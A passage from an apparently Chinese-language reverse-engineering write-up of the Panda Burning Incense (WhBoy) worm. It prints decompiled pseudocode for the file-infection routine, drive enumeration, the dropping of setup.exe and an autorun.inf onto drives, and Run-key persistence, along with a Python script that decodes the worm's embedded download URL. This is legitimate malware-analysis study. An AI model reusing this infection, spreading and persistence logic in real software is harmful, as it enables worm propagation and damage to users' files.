      ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)aDesktopIni_1;// "\\Desktop_.ini"
      System::__linkproc__ LStrCatN(&v93, 3);
      sub_407650(v93, &v102, a2, a3, a4);
      GetLocalTime(&SystemTime);
      sub_40576C(SystemTime.wYear, (int)&System::AnsiString_2);
      System::AnsiString_1 = System::AnsiString_2;
      ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)_Desktop__ini;// 获取时间
      sub_40576C(SystemTime.wMonth, (int)&__Desktop_.ini_1);
      __Desktop_.ini = __Desktop_.ini_1;
      __Desktop_.ini_2 = _Desktop__ini;
      sub_40576C(SystemTime.wDay, (int)&ExceptionList_3);
      ExceptionList_1 = ExceptionList_3;
      System::__linkproc__ LStrCatN(&v101, 5);
      System::__linkproc__ LStrCmp(v102, v101);
      if ( !v5 )
      {
        System::__linkproc__ LStrCatN(&v88, 3);
        lpFileName_2 = (const CHAR *)System::__linkproc__ LStrToPChar(v88);
        SetFileAttributesA(lpFileName_2, 0x80u);
        Sleep(1u);
        GetLocalTime(&SystemTime);
        sub_40576C(SystemTime.wYear, (int)&dwFileAttributes);
        dwFileAttributes_2 = dwFileAttributes;
        sub_40576C(SystemTime.wMonth, (int)&v86);
        sub_40576C(SystemTime.wDay, (int)&v85);
        System::__linkproc__ LStrCatN(&v101, 5);
        System::__linkproc__ LStrCatN(&v84, 3);
        Mxdsql::ShowSQLWindow(v101, v84);
        System::__linkproc__ LStrCatN(&v83, 3);
        lpFileName_3 = (const CHAR *)System::__linkproc__ LStrToPChar(v83);
        SetFileAttributesA(lpFileName_3, dwFileAttributes_2);
        Sleep(1u);
        goto LABEL_32;
      }
      System::__linkproc__ LStrCat3(&v89, n128_1, System::AnsiString);
      sub_4087E8(v89);                          // 另一个自循环
```

#### sub_407f00

看到这个0xa00000警觉起来，大于10Mb大小的文件没有被感染，于是猜测感染的核心代码就在附近

最终定位到函数sub_0x7f00

![](./images/39.webp)

分析感染行为，在被感染程序前插入源病毒，文件尾加上特征后缀”whboy”+被感染程序原名称+”.exe”+”\x02”+文件大小+“\x01”

```c
int __usercall sub_407F00@<eax>(int a1@<eax>, int Buffer@<ebx>, int Servername@<edi>, int a4@<esi>)
{
  char v4; // zf
  const CHAR *lpFileName; // ebx
  const CHAR *lpExistingFileName; // eax
  int v7; // eax
  int v8; // eax
  int v9; // eax
  int v10; // eax
  int v11; // eax
  int v12; // eax
  int v13; // eax
  unsigned int v15[3]; // [esp-18h] [ebp-214h] BYREF
  unsigned int v16[2]; // [esp-Ch] [ebp-208h] BYREF
  int *v17; // [esp-4h] [ebp-200h]
  int v18; // [esp+Ch] [ebp-1F0h] BYREF
  int v19; // [esp+10h] [ebp-1ECh] BYREF
  int v20; // [esp+14h] [ebp-1E8h]
  int v21; // [esp+18h] [ebp-1E4h]
  int v22; // [esp+1Ch] [ebp-1E0h] BYREF
  _BYTE v23[460]; // [esp+20h] [ebp-1DCh] BYREF
  int v24; // [esp+1ECh] [ebp-10h] BYREF
  int v25; // [esp+1F0h] [ebp-Ch] BYREF
  _BYTE *v26; // [esp+1F4h] [ebp-8h] BYREF
  int v27; // [esp+1F8h] [ebp-4h]
  int savedregs; // [esp+1FCh] [ebp+0h] BYREF

  v19 = 0;
  v18 = 0;
  v20 = 0;
  v21 = 0;
  v22 = 0;
  v26 = 0;
  v25 = 0;
  v24 = 0;
  v27 = a1;
  System::__linkproc__ LStrAddRef(a1);
  v17 = &savedregs;
  v16[1] = (unsigned int)&loc_408145;
  v16[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v16);
  v15[2] = (unsigned int)&savedregs;
  v15[1] = (unsigned int)&loc_408110;
  v15[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v15);
  sub_405534(v27, &v22);                        // 读取目标程序文件名
  if ( !(unsigned __int8)sub_4077B4(v22) )
  {
    System::Randomize();
    System::ParamStr(0);                        // 获取源病毒程序路径
    System::__linkproc__ LStrCmp(v27, v21);     // 比较，若不相等
    if ( !v4 )
    {
      System::__linkproc__ LStrClr(&v26);
      sub_407650(v27, (int *)&v26, Buffer, Servername, a4);// 读取要感染的文件内容到内存中
      if ( v26 )
      {
        if ( (int)__linkproc__ LStrPos(
                    aWhboy,                     // "WhBoy"
                    v26) <= 0 )
        {
          lpFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v27);
          SetFileAttributesA(lpFileName, 0x80u);// 设置文件属性为正常
          Sleep(1u);
          System::ParamStr(0);
          lpExistingFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v20);
          if ( CopyFileA(lpExistingFileName, lpFileName, 0) )// 把源病毒程序复制给目标程序，此时完成感染
          {
            sub_405534(v27, &v19);
            v7 = unknown_libname_113((int)v26);
            sub_40576C(v7, (int)&v18);
            System::__linkproc__ LStrCatN(&v24, 6);
            System::__linkproc__ LStrLAsg(&v25, v26);
            System::__linkproc__ Assign(v23, v27);
            *off_40E2BC = 2;
            v8 = System::__linkproc__ Append(v23);
            System::__linkproc__ _IOTest(v8);
            v9 = System::__linkproc__ WriteLString((int)v23, v25);// 把源文件内容接着写到被感染文件的后面
            v10 = System::__linkproc__ Flush(v9);
            System::__linkproc__ _IOTest(v10);
            v11 = System::__linkproc__ WriteLString((int)v23, v24);// 写入后缀，格式为"whboy"+被感染程序原名称+".exe"+"\x02"+文件大小+“\x01"
            v12 = System::__linkproc__ Flush(v11);
            System::__linkproc__ _IOTest(v12);
            v13 = System::__linkproc__ Close(v23);
            System::__linkproc__ _IOTest(v13);
          }
        }
      }
    }
  }
  __writefsdword(0, v15[0]);
  __writefsdword(0, v16[0]);
  System::__linkproc__ LStrArrayClr(&loc_40814C);
  return System::__linkproc__ LStrArrayClr(v17);
}
```

![](./images/40.webp)

![](./images/41.webp)

### sub_40c374

设置了一个定时器，点进去看看

![](./images/42.webp)

#### sub_40bc88

本函数的功能为遍历盘符，获取可用的，故重命名为GetRootPath

```c
int __usercall GetRootPath@<eax>(
        int a1@<eax>,
        unsigned int a2@<ebx>,
        unsigned int a3@<edi>,
        unsigned int lpFileName@<esi>)
{
  int i; // esi
  const CHAR *lpRootPathName; // eax
  __int16 DriveTypeA; // ax
  unsigned int v9[6]; // [esp-18h] [ebp-24h] BYREF
  int v10; // [esp+0h] [ebp-Ch] BYREF
  int v11; // [esp+4h] [ebp-8h] BYREF
  int v12; // [esp+8h] [ebp-4h] BYREF
  int savedregs; // [esp+Ch] [ebp+0h] BYREF

  v12 = 0;
  v11 = 0;
  v10 = 0;
  v9[5] = a2;
  v9[4] = lpFileName;
  v9[3] = a3;
  v9[2] = (unsigned int)&savedregs;
  v9[1] = (unsigned int)&loc_40BD18;
  v9[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v9);
  for ( i = 0; i != 26; ++i )                   // 遍历盘符A-Z
  {
    unknown_libname_108((int)&v11);
    System::__linkproc__ LStrCat3(&v12, v11, sub_40BD30);
    lpRootPathName = (const CHAR *)System::__linkproc__ LStrToPChar(v12);
    DriveTypeA = GetDriveTypeA(lpRootPathName); // 获取盘符属性
    if ( DriveTypeA == 3 || DriveTypeA == 4 || DriveTypeA == 2 )// DriveTypeA == 3 || DriveTypeA == 4 || DriveTypeA == 2（即 DRIVE_FIXED、DRIVE_REMOTE、DRIVE_REMOVABLE）
                                                // 盘符属性符合则记录
    {
      unknown_libname_108((int)&v10);
      System::__linkproc__ LStrCat(a1, v10);
    }
  }
  __writefsdword(0, v9[0]);
  return System::__linkproc__ LStrArrayClr(&loc_40BD1F);
}
```

#### sub_40bd34

此函数的作用是打开文件并读取进程序内存，故重命名为OpenAndRead_File

```c
int __usercall OpenAndRead_File@<eax>(
        int System::AnsiString@<eax>,
        int *a2@<edx>,
        int __strlen@<ebx>,
        int a4@<edi>,
        int lpFileName@<esi>)
{
  int v6; // eax
  int v7; // eax
  int v8; // esi
  int v9; // eax
  int v10; // eax
  int v11; // eax
  unsigned int v13[3]; // [esp-24h] [ebp-517Ch] BYREF
  unsigned int v14[2]; // [esp-18h] [ebp-5170h] BYREF
  int *v15; // [esp-10h] [ebp-5168h]
  int v16; // [esp-Ch] [ebp-5164h]
  int lpFileName_1; // [esp-8h] [ebp-5160h]
  int __strlen_1; // [esp-4h] [ebp-515Ch]
  int v19; // [esp+0h] [ebp-5158h] BYREF
  _BYTE v20[20480]; // [esp+4h] [ebp-5154h] BYREF
  _BYTE v21[332]; // [esp+5004h] [ebp-154h] BYREF
  _BYTE v22[4]; // [esp+5150h] [ebp-8h] BYREF
  int System::AnsiString_1; // [esp+5154h] [ebp-4h] BYREF
  int savedregs; // [esp+5158h] [ebp+0h] BYREF

  __strlen_1 = __strlen;
  lpFileName_1 = lpFileName;
  v16 = a4;
  v19 = 0;
  System::AnsiString_1 = System::AnsiString;
  System::__linkproc__ LStrAddRef(System::AnsiString);
  v15 = &savedregs;
  v14[1] = (unsigned int)&loc_40BE6D;
  v14[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v14);
  v13[2] = (unsigned int)&savedregs;
  v13[1] = (unsigned int)&loc_40BE42;
  v13[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v13);
  System::__linkproc__ LStrClr(a2);
  System::__linkproc__ Assign(v21, System::AnsiString_1);
  *off_40E2BC = 0;
  v6 = System::__linkproc__ ResetFile(v21, 1);
  System::__linkproc__ _IOTest(v6);
  v7 = System::__linkproc__ FileSize(v21);
  v8 = System::__linkproc__ _IOTest(v7);
  while ( 1 )
  {
    v10 = System::__linkproc__ EofFile(v21);
    if ( (unsigned __int8)System::__linkproc__ _IOTest(v10) )
      break;
    v9 = System::__linkproc__ BlockRead(v22);
    System::__linkproc__ _IOTest(v9);
    System::__linkproc__ LStrFromPCharLen(&v19, v20, 20480);
    System::__linkproc__ LStrCat(a2, v19);
  }
  v11 = System::__linkproc__ Close(v21);
  System::__linkproc__ _IOTest(v11);
  if ( v8 < unknown_libname_113(*a2) )
    System::__linkproc__ LStrCopy(a2);
  __writefsdword(0, v13[0]);
  __writefsdword(0, v14[0]);
  v15 = (int *)&loc_40BE74;
  System::__linkproc__ LStrClr(&v19);
  return System::__linkproc__ LStrClr(&System::AnsiString_1);
}
```

具体行为就是在盘符根目录（不包括A、B盘符）创建setup.exe以及autorun.inf

setup.exe内容和病毒源文件相同

autorun.inf内容为，目的是在插入媒介（通常是光盘或曾被利用的 U 盘）时提示或尝试自动运行同目录下的 `setup.exe`

推测为感染可移动介质的手段

```
[AutoRun]
OPEN=setup.exe
shellexecute=setup.exe
shell\Auto\command=setup.exe
```

```c
v26 = &savedregs;
  v25[1] = (unsigned int)&loc_40C2C6;
  v25[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v25);
  v24[2] = (unsigned int)&savedregs;
  v24[1] = (unsigned int)&loc_40C291;
  v24[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v24);         // SEH设置完成
  System::__linkproc__ LStrClr(&v40);
  System::__linkproc__ LStrClr(&System::AnsiString);
  System::__linkproc__ LStrClr(&System::AnsiString_1);// 字符串释放完毕
  GetRootPath((int)&v40, a1, a2, (unsigned int)lpFileName);// 获取可利用的根目录
  if ( v40 )
  {
    __strlen = unknown_libname_113(v40);        // 等于strlen
    if ( __strlen >= 1 )
    {
      do                                        // 对可利用的盘符根目录循环操作，排除A、B盘符
      {
        unknown_libname_108((int)v33);
        Sysutils::AnsiUpperCase(v33[0]);        // 全大写
        v22 = (_BYTE *)v33[1];
        Sysutils::AnsiUpperCase((const int)System::AnsiString_10);
        if ( !__linkproc__ LStrPos((_BYTE *)v32[2], v22) )// 排除A、B
        {
          unknown_libname_108((int)v32);
          Sysutils::AnsiUpperCase(v32[0]);
          v23 = (_BYTE *)v32[1];
          Sysutils::AnsiUpperCase((const int)System::AnsiString_11);
          if ( !__linkproc__ LStrPos((_BYTE *)v31[1], v23) )
          {
            unknown_libname_108((int)v31);
            System::__linkproc__ LStrCat3(&System::AnsiString, v31[0], aSetupExe_0);// ":\\setup.exe"
            unknown_libname_108((int)&v30);
            System::__linkproc__ LStrCat3(&System::AnsiString_1, v30, aAutorunInf);// ":\\autorun.inf"
            if ( (unsigned __int8)Sysutils::FileExists(System::AnsiString) )// 判断C:\\setup.exe是否存在，若存在，进入以下if分支
            {
              System::ParamStr(0);
              OpenAndRead_File(v29[1], &v37, __strlen, a2, (int)lpFileName);// 打开并读取C:\Windows\System32\drivers\spo0lsv.exe
              OpenAndRead_File(System::AnsiString, &v36, __strlen, a2, (int)lpFileName);// 打开并读取C:\\setup.exe
              System::__linkproc__ LStrCmp(v37, v36);// 比较已存在的C:\\setup.exe和C:\Windows\System32\drivers\spo0lsv.exe的内容是否相同，不同，则删除原C:\\setup.exe，把C:\Windows\System32\drivers\spo0lsv.exe复制过来
              if ( !v4 )
              {
                lpFileName = (const CHAR *)System::__linkproc__ LStrToPChar(System::AnsiString);
                SetFileAttributesA(lpFileName, 0x80u);
                if ( !DeleteFileA(lpFileName) )
                  break;
                unknown_libname_108((int)v29);
                System::__linkproc__ LStrCat(v29, aSetupExe_0);// ":\\setup.exe"
                lpNewFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v29[0]);
                System::ParamStr(0);
                lpExistingFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v28[1]);
                if ( !CopyFileA(lpExistingFileName, lpNewFileName, 0) )
                  break;
              }
            }
            else                                // 若C:\\setup.exe不存在
            {
              unknown_libname_108((int)v28);
              System::__linkproc__ LStrCat(v28, aSetupExe_0);// ":\\setup.exe"
              lpNewFileName_1 = (const CHAR *)System::__linkproc__ LStrToPChar(v28[0]);
              System::ParamStr(0);
              lpExistingFileName_1 = (const CHAR *)System::__linkproc__ LStrToPChar(v27[1]);
              if ( !CopyFileA(lpExistingFileName_1, lpNewFileName_1, 0) )
                break;
            }
            if ( (unsigned __int8)Sysutils::FileExists(System::AnsiString_1) )// 判断C:\\autorun.inf是否存在，具体逻辑同上
            {                                   // 若存在
              OpenAndRead_File(System::AnsiString_1, &v35, __strlen, a2, (int)lpFileName);
              System::__linkproc__ LStrCmp(v35, aAutorunOpenSet);// 已存在的C:\\autorun.inf其内容是否等于"[AutoRun]\r\nOPEN=setup.exe\r\nshellexecute=setup.exe\r\nshell\\Auto\\command=setup.exe\r\n"
              if ( !v4 )                        // 若不等，则删除，重新创建写入
              {
                lpFileName = (const CHAR *)System::__linkproc__ LStrToPChar(System::AnsiString_1);
                SetFileAttributesA(lpFileName, 0x80u);
                if ( !DeleteFileA(lpFileName) )
                  break;
                FileA_0 = CreateFileA_0(lpFileName, 0x40000000u, 0, 0, 2u, 0, 0);
                CloseHandle_0(FileA_0);
                System::__linkproc__ Assign(v34, System::AnsiString_1);
                *off_40E2BC = 2;
                v8 = System::__linkproc__ Append(v34);
                System::__linkproc__ _IOTest(v8);
                _[AutoRun]_r_nOPEN_setup.exe_r_nshellexecute_setup.exe_r_nshell = System::__linkproc__ WriteLString(
                                                                                    (int)v34,
                                                                                    (int)aAutorunOpenSet);// "[AutoRun]\r\nOPEN=setup.exe\r\nshellexecute=setup.exe\r\nshell\\Auto\\command=setup.exe\r\n"
                v10 = System::__linkproc__ Flush(_[AutoRun]_r_nOPEN_setup.exe_r_nshellexecute_setup.exe_r_nshell);
                System::__linkproc__ _IOTest(v10);
                v11 = System::__linkproc__ Close(v34);
                System::__linkproc__ _IOTest(v11);
              }
            }
            else                                // 不存在，直接创建写入
            {
              lpFileName_1 = (const CHAR *)System::__linkproc__ LStrToPChar(System::AnsiString_1);
              hObject = CreateFileA_0(lpFileName_1, 0x40000000u, 0, 0, 2u, 0, 0);
              CloseHandle_0(hObject);
              System::__linkproc__ Assign(v34, System::AnsiString_1);
              *off_40E2BC = 2;
              v14 = System::__linkproc__ Append(v34);
              System::__linkproc__ _IOTest(v14);
              _[AutoRun]_r_nOPEN_setup.exe_r_nshellexecute_setup.exe_r_nshell_1 = System::__linkproc__ WriteLString(
                                                                                    (int)v34,
                                                                                    (int)aAutorunOpenSet);// "[AutoRun]\r\nOPEN=setup.exe\r\nshellexecute=setup.exe\r\nshell\\Auto\\command=setup.exe\r\n"
              v16 = System::__linkproc__ Flush(_[AutoRun]_r_nOPEN_setup.exe_r_nshellexecute_setup.exe_r_nshell_1);
              System::__linkproc__ _IOTest(v16);
              v17 = System::__linkproc__ Close(v34);
              System::__linkproc__ _IOTest(v17);
            }
            unknown_libname_108((int)v27);      // 设置文件属性
            System::__linkproc__ LStrCat(v27, aSetupExe_0);// ":\\setup.exe"
            lpFileName_2 = (const CHAR *)System::__linkproc__ LStrToPChar(v27[0]);
            SetFileAttributesA(lpFileName_2, 7u);
            lpFileName_3 = (const CHAR *)System::__linkproc__ LStrToPChar(System::AnsiString_1);
            SetFileAttributesA(lpFileName_3, 7u);
          }
        }
        --__strlen;
      }
      while ( __strlen );
    }
  }
  __writefsdword(0, v24[0]);
  __writefsdword(0, v25[0]);
  System::__linkproc__ LStrArrayClr(&loc_40C2CD);// 清空字符串数组
  System::__linkproc__ LStrArrayClr(v26);
}
```

### sub_40BACC

此处开始一个线程

![](./images/43.webp)

点进sub_40ba8c，再进入sub_40b864

很明显的网络行为

![](./images/44.webp)

### 具体流程

![](./images/45.webp)

## sub_40d088

设置了6个定时器，最短的1秒，最长的30分钟

![](./images/46.webp)

### sub_40CEE4

主要是修改注册表启动项的

```c
void __stdcall sub_40CEE4()
{
  _DWORD v0[2]; // [esp-Ch] [ebp-14h] BYREF
  int *v1; // [esp-4h] [ebp-Ch]
  unsigned int v2; // [esp+0h] [ebp-8h] BYREF
  int v3; // [esp+4h] [ebp-4h] BYREF
  int savedregs; // [esp+8h] [ebp+0h] BYREF

  v3 = 0;
  v2 = 0;
  v1 = &savedregs;
  v0[1] = &loc_40CF69;
  v0[0] = NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v0);
  sub_406E2C(v0[0], &loc_40CF69, &savedregs);   // 杀软检测并关闭
  GetSystemDirectory((int *)&v2);               // 返回C:\Windows\System32
  System::__linkproc__ LStrCatN(&v3, 3);        // 得到源病毒路径
  v1 = (int *)System::__linkproc__ LStrToPChar(v3);
  sub_4051BC(                                   // 将源病毒路径写入启动项
    (LPCSTR)0x80000001,
    aSoftwareMicros,                            // "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    (BYTE *)aSvcshare);                         // "svcshare"
  sub_4059F0(                                   // 将文件属性设置为隐藏
    -2147483646,
    SOFTWARE__Microsoft__Windows__CurrentVersion__Explorer__Advance,// "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced\\Folder\\Hidden\\SHOWALL\\CheckedValue"
    0);
  __writefsdword(0, v2);
  System::__linkproc__ LStrArrayClr(&loc_40CF70);
}
```

![](./images/47.webp)

### sub_40d040

套娃

![](./images/48.webp)

创建线程sub_40c9b0，进去看看

![](./images/49.webp)

内部的功能是访问一个url，下载恶意代码并执行

这个url是加密后硬编码在程序中

![](./images/50.webp)

![](./images/51.webp)

#### sub_40c4ec

进入这个解密函数看看，伪代码层面看不出来加密过程，需要看汇编

```c
int __usercall decode_url@<eax>(
        int a1@<eax>,
        int a2@<edx>,
        unsigned int a3@<ebx>,
        unsigned int a4@<edi>,
        unsigned int a5@<esi>)
{
  int v5; // esi
  int v6; // ebx
  unsigned int v8[6]; // [esp-18h] [ebp-2Ch] BYREF
  int v9; // [esp+0h] [ebp-14h] BYREF
  int v10; // [esp+4h] [ebp-10h] BYREF
  int v11; // [esp+8h] [ebp-Ch] BYREF
  int v12; // [esp+Ch] [ebp-8h]
  int encryp_url; // [esp+10h] [ebp-4h] BYREF
  int savedregs; // [esp+14h] [ebp+0h] BYREF

  v11 = 0;
  v10 = 0;
  v9 = 0;
  v8[5] = a3;
  v8[4] = a5;
  v8[3] = a4;
  v12 = a2;
  encryp_url = a1;
  System::__linkproc__ LStrAddRef(a1);
  v8[2] = (unsigned int)&savedregs;
  v8[1] = (unsigned int)&loc_40C5C1;
  v8[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v8);
  if ( encryp_url )
  {
    System::__linkproc__ LStrLAsg(&v10, aXboy); // "xboy"
    System::__linkproc__ LStrClr(&v11);         // 申请一个字符串空间
    v5 = unknown_libname_113(encryp_url);       // 加密url的长度
    if ( v5 > 0 )
    {
      v6 = 1;
      do
      {
        unknown_libname_113(v10);               // "xboy"的长度4
        unknown_libname_108((int)&v9);
        System::__linkproc__ LStrCat(&v11, v9);
        ++v6;
        --v5;
      }
      while ( v5 );
    }
    System::__linkproc__ LStrAsg(v12, v11);
  }
  else
  {
    System::__linkproc__ LStrClr(v12);
  }
  __writefsdword(0, v8[0]);
  System::__linkproc__ LStrArrayClr(&loc_40C5C8);
  return System::__linkproc__ LStrClr(&encryp_url);
}
```

```
seg000:0040C550                 call    unknown_libname_113 ; BDS 2005-2007 and Delphi6-7 Visual Component Library
seg000:0040C550                                         ; Delphi 5 Visual Component Library
seg000:0040C555                 push    eax
seg000:0040C556                 mov     eax, ebx
seg000:0040C558                 pop     edx
seg000:0040C559                 mov     ecx, edx
seg000:0040C55B                 cdq
seg000:0040C55C                 idiv    ecx
seg000:0040C55E                 mov     edi, edx
seg000:0040C560                 inc     edi
seg000:0040C561                 mov     eax, [ebp+var_10]
seg000:0040C564                 movzx   eax, byte ptr [eax+edi-1]
seg000:0040C569                 mov     ecx, 0Ah
seg000:0040C56E                 xor     edx, edx
seg000:0040C570                 div     ecx
seg000:0040C572                 mov     eax, [ebp+encryp_url]
seg000:0040C575                 movzx   eax, byte ptr [eax+ebx-1]
seg000:0040C57A                 xor     edx, eax
seg000:0040C57C                 lea     eax, [ebp+var_14]
```

给出python的解密脚本

```python
key = "xboy"
encrypt_data =
decode_data = []
magic_num = 10
for i in range(len(encrypt_data)):
    decode_data.append(chr((ord(key[(i+1)%4]) % magic_num) ^ encrypt_data[i]))

print("".join(decode_data))
```

### sub_40d048

创建两个线程，第一个和sub_40d040一样；第二个则是关闭网络共享

![](./images/52.webp)

#### sub_40cdec

![](./images/53.webp)

### sub_407430

套娃

![](./images/54.webp)

停止、删除windwos服务，删除杀软启动项

![](./images/55.webp)

### sub_40cc4c

访问几个常见网站

![](./images/56.webp)

### sub_40c728

同样的下载恶意代码并执行，就是url不一样

![](./images/57.webp)

### 具体流程

![](./images/58.webp)

## 流程图

![](./images/59.webp)

# 0xff.写在最后

笔者花了两天时间，粗略的把这个老古董给分析了一下

挺有意思的，“小而精致”用来评价熊猫烧香鼠鼠觉得没啥大问题

同时笔者也有借口两天不看行测申论这种ex玩意了😋

还是喜欢这种兴趣主导的学习😭😭😭😭

但是鼠鼠还是没解决怎么5.0的火绒剑一跑就崩的问题👊

# Refer

[经典病毒分析——熊猫烧香 - 吾爱破解 - 52pojie.cn](https://www.52pojie.cn/thread-1569939-1-1.html)

[xiongmao/熊猫烧香_analysis.zip at main · Korey0sh1/xiongmao](https://github.com/Korey0sh1/xiongmao/blob/main/%E7%86%8A%E7%8C%AB%E7%83%A7%E9%A6%99_analysis.zip)笔者把文件打包好了😋
